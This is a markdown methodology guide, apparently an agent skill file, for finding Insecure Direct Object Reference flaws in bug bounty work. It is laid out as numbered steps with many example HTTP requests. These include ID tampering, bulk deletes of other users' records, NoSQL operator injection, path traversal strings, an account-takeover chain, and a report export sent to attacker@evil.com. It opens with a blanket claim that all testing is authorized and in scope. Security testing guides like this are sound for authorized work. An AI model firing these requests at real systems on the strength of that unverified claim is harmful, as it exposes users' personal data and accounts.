# Insecure Direct Object Reference (IDOR) — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Sequential Integer IDs** — /api/users/123, /api/orders/456 (increment/decrement to access others)
2. **UUID/GUID References** — /api/documents/550e8400-e29b-41d4... (may be predictable or leaked)
3. **Encoded IDs** — Base64, hex, or custom-encoded object references in parameters
4. **API Endpoints** — REST /resource/{id}, GraphQL queries with ID arguments
5. **File References** — /download?file=report_123.pdf, /attachments/{id}
6. **Webhook/Callback URLs** — Webhook IDs, callback tokens in URLs
7. **Multi-Step Flows** — Object references in checkout, password reset, email change flows
8. **Export/Report Functions** — /export?report_id=X, /api/reports/{id}/download
9. **Admin Functions** — /admin/user/{id}/edit, /manage/order/{id}
10. **Hidden Parameters** — user_id, account_id, org_id in request bodies not shown in UI
11. **GraphQL Queries** — node(id: "..."), user(id: ...) without authorization
12. **WebSocket Messages** — Object IDs in WebSocket message payloads
13. **Email/Notification Tokens** — Unsubscribe links, verification tokens, magic links
14. **Batch/Bulk Operations** — Array of IDs in bulk delete, bulk update endpoints
15. **S3/Cloud Storage URLs** — Presigned URLs with predictable object keys

## Testing Methodology

### Step 1: Map Object References
For every request containing an identifier:
- Note the parameter name and location (URL path, query, body, header)
- Note the ID format (integer, UUID, base64, hex, hash)
- Note the HTTP method and endpoint pattern
- Create two test accounts (Account A and Account B)
- Record object IDs belonging to each account

### Step 2: Horizontal IDOR (Same Role, Different User)

**Direct ID manipulation:**
```
# Original request (Account A)
GET /api/users/1001/profile
Authorization: Bearer TOKEN_A

# IDOR test (access Account B's data)
GET /api/users/1002/profile
Authorization: Bearer TOKEN_A
```

**Body parameter IDOR:**
```
# Original
POST /api/settings
{"user_id": 1001, "theme": "dark"}

# IDOR
POST /api/settings
{"user_id": 1002, "theme": "dark"}
```

**Array/batch IDOR:**
```
# Original
POST /api/bulk-delete
{"ids": [1001]}

# IDOR — include other users' objects
POST /api/bulk-delete
{"ids": [1001, 1002, 1003]}
```

### Step 3: Vertical IDOR (Escalate Role)

**Access admin resources as regular user:**
```
# Admin endpoint discovered via JS source analysis
GET /api/admin/users
Authorization: Bearer REGULAR_USER_TOKEN

# Admin action with regular user token
DELETE /api/admin/users/1002
Authorization: Bearer REGULAR_USER_TOKEN
```

**Role parameter manipulation:**
```
POST /api/users/1001/update
{"name": "test", "role": "admin"}
// or
{"name": "test", "is_admin": true}
```

### Step 4: ID Format Bypass Techniques

**Encoded IDs:**
```
# Base64
/api/users/MTAwMQ==  → decodes to 1001
# Try encoding other IDs
echo -n "1002" | base64  → MTAwMg==
/api/users/MTAwMg==

# Hex
/api/users/3e9  → 0x3e9 = 1001
/api/users/3ea  → 1002

# Hashed IDs (MD5/SHA1 of sequential integers)
# If id=c4ca4238a0b923820dcc509a6f75849b (MD5 of "1")
# Try MD5 of "2": c81e728d9d4c2f636f067f89cc14862c
```

**UUID prediction:**
```
# UUID v1 contains timestamp — if you know when accounts were created,
# you can predict adjacent UUIDs
# UUID v4 is random — cannot be predicted, but may be leaked elsewhere

# Check for UUID leakage in:
# - API responses listing other objects
# - Error messages
# - HTML source / JavaScript
# - Referrer headers
# - Websocket messages
# - Public profiles
```

**Parameter wrapping:**
```
# If server uses ORM, try JSON object instead of plain value
GET /api/users?id=1001          → access denied
GET /api/users?id[]=1001        → may bypass check
GET /api/users?id={"$gt":1000}  → NoSQL-style (MongoDB)
POST /api/users {"id": {"$ne": -1}}  → returns all
```

### Step 5: HTTP Method Switching

```
# If GET is protected, try other methods
GET /api/users/1002 → 403 Forbidden
PUT /api/users/1002 → 200 OK (update works!)
PATCH /api/users/1002 → 200 OK
DELETE /api/users/1002 → 200 OK
POST /api/users/1002 → 200 OK

# Method override headers
X-HTTP-Method-Override: PUT
X-Method-Override: DELETE
_method=PATCH (in body)
```

### Step 6: Path Traversal in Object References

```
# Dot-dot-slash in object paths
/api/users/1001/documents/../../1002/documents/secret.pdf

# Encoded
/api/users/1001/documents/%2e%2e%2f1002%2fdocuments%2fsecret.pdf

# Double encoding
/api/users/1001/documents/%252e%252e%252f1002
```

### Step 7: GraphQL IDOR

```graphql
# Direct node query
query {
  node(id: "VXNlcjoxMDAy") {  # Base64 of "User:1002"
    ... on User {
      email
      phone
      ssn
    }
  }
}

# Introspection to find queryable types
query {
  __schema {
    types {
      name
      fields { name }
    }
  }
}

# Batch query to enumerate
query {
  user1: user(id: 1001) { email }
  user2: user(id: 1002) { email }
  user3: user(id: 1003) { email }
}
```

### Step 8: IDOR in File Operations

```
# Download other users' files
/download?file_id=12345
/api/attachments/12345/download
/files/invoices/INV-2024-001.pdf → try INV-2024-002.pdf

# S3 presigned URL prediction
# If key pattern is: uploads/{user_id}/{filename}
# Try: uploads/1002/profile.jpg

# Directory listing in cloud storage
# If bucket is public or misconfigured:
https://s3.amazonaws.com/target-bucket/?prefix=uploads/
```

### Step 9: IDOR in Webhooks and Callbacks

```
# Webhook management
GET /api/webhooks/wh_abc123  → try wh_abc124
DELETE /api/webhooks/wh_other_users_webhook

# Callback URLs with tokens
/callback?token=abc123  → try other tokens
/unsubscribe?token=abc123&email=victim@test.com

# Payment callbacks
/payment/success?order_id=ORD-1234  → change order ID
```

## Advanced Techniques

### IDOR via Race Condition
```
# If access check and data fetch are separate operations:
# 1. Create a resource
# 2. Quickly access it before ownership is fully assigned
# 3. Or: two concurrent requests where one changes ownership
```

### IDOR in Multi-Tenant Applications
```
# Tenant isolation bypass
GET /api/v1/data
X-Tenant-ID: tenant_b  (while authenticated as tenant_a)

# Or via subdomain
# tenant-a.app.com → try tenant-b.app.com with tenant-a cookies
```

### IDOR via Parameter Pollution
```
# HTTP Parameter Pollution
/api/user?id=1001&id=1002
# Server may use first (checked) or last (unchecked) value

# JSON parameter pollution
{"user_id": 1001, "user_id": 1002}
# Parser may use last occurrence
```

### IDOR Chaining
```
# IDOR → Read → escalate to Write
1. Find read IDOR: GET /api/users/1002/settings → reveals API key
2. Use leaked API key for write access

# IDOR → ATO chain
1. IDOR to read email: GET /api/users/1002/profile → email revealed
2. Trigger password reset for that email
3. IDOR to read reset token: GET /api/users/1002/reset-token

# IDOR → Mass data exposure
1. Find IDOR with sequential IDs
2. Script to enumerate all IDs
3. Report mass PII exposure
```

### IDOR in WebSocket
```javascript
// Subscribe to other users' channels
ws.send(JSON.stringify({
  "action": "subscribe",
  "channel": "user_1002_notifications"
}));

// Access other users' messages
ws.send(JSON.stringify({
  "action": "get_history",
  "conversation_id": "conv_other_user"
}));
```

### Blind IDOR Detection

**Timing-based:**
```
# Different response times for existing vs non-existing resources
# Measure: GET /api/users/VALID_ID (200ms) vs /api/users/INVALID_ID (50ms)
# Longer processing time = resource exists and was processed
```

**Error message differences:**
```
GET /api/users/999   → "Forbidden" (exists, no access)
GET /api/users/99999 → "Not Found" (doesn't exist)
# "Forbidden" confirms existence — information disclosure even if data not leaked
```

**Side-channel via secondary features:**
```
# Share feature: "User not found" vs "Shared successfully"
# Invite feature: different error for existing vs non-existing user
# @ mention / autocomplete: reveals valid usernames
# Profile picture: 200 for existing user, 404 for non-existing
```

### IDOR in API Versioning

```
# Auth check added to v2, missing from v1
GET /api/v1/users/VICTIM_ID → 200 OK (no auth check)
GET /api/v2/users/VICTIM_ID → 403 Forbidden (auth added)

# Dev/internal API versions
GET /api/internal/users/VICTIM_ID → 200
GET /api/beta/users/VICTIM_ID → 200
GET /api/unstable/users/VICTIM_ID → 200

# Mobile API has weaker controls
GET /api/mobile/v1/users/VICTIM_ID → 200
GET /api/app/users/VICTIM_ID → 200
```

### IDOR in Export/Report Functions

```
# Report generation with manipulable scope
GET /api/reports/export?user_id=VICTIM_ID&format=csv
GET /api/data/download?scope=all&include=sensitive
POST /api/reports/generate {"user_ids": [VICTIM_1, VICTIM_2], "fields": ["email", "phone"]}

# Scheduled report manipulation
PUT /api/reports/schedule/123 {"recipients": ["attacker@evil.com"], "scope": "all_users"}
```

## Impact Escalation
- **Read IDOR** → demonstrate PII exposure (emails, names, addresses, payment info)
- **Write IDOR** → demonstrate data modification (profile change, settings, privilege escalation)
- **Delete IDOR** → demonstrate resource destruction (files, accounts, data)
- **Financial IDOR** → demonstrate access to invoices, payment details, fund transfers
- **IDOR → ATO** → email change/password reset/2FA disable on victim's account
- **Mass enumeration** → calculate total affected users (sequential IDs = easy to enumerate all)

## References
- Getting all the CD keys of any game ($20K Valve, 638 upvotes)
- Exfiltrate and mutate repository and project data through injected templated service ($11K GitLab, 762 upvotes)
- Hacker can bypass 2FA and reporter blacklist through embedded form ($10K HackerOne)
- Account Takeover via billing ($8K Chaturbate)
- Pull any Insights/NRQL data from any NR account ($2.5K New Relic)
- IDOR deletes photos and albums from gallery ($1.5K Pornhub, 266 upvotes)
- Unauthorized access to all collections, products, pages ($2.5K Shopify)
- 256+ IDOR writeups catalogued from bug bounty reports
- GraphQL IDOR enumeration techniques
- UUID v1 prediction attacks
- Multi-tenant IDOR isolation bypass
- IDOR to ATO chaining patterns
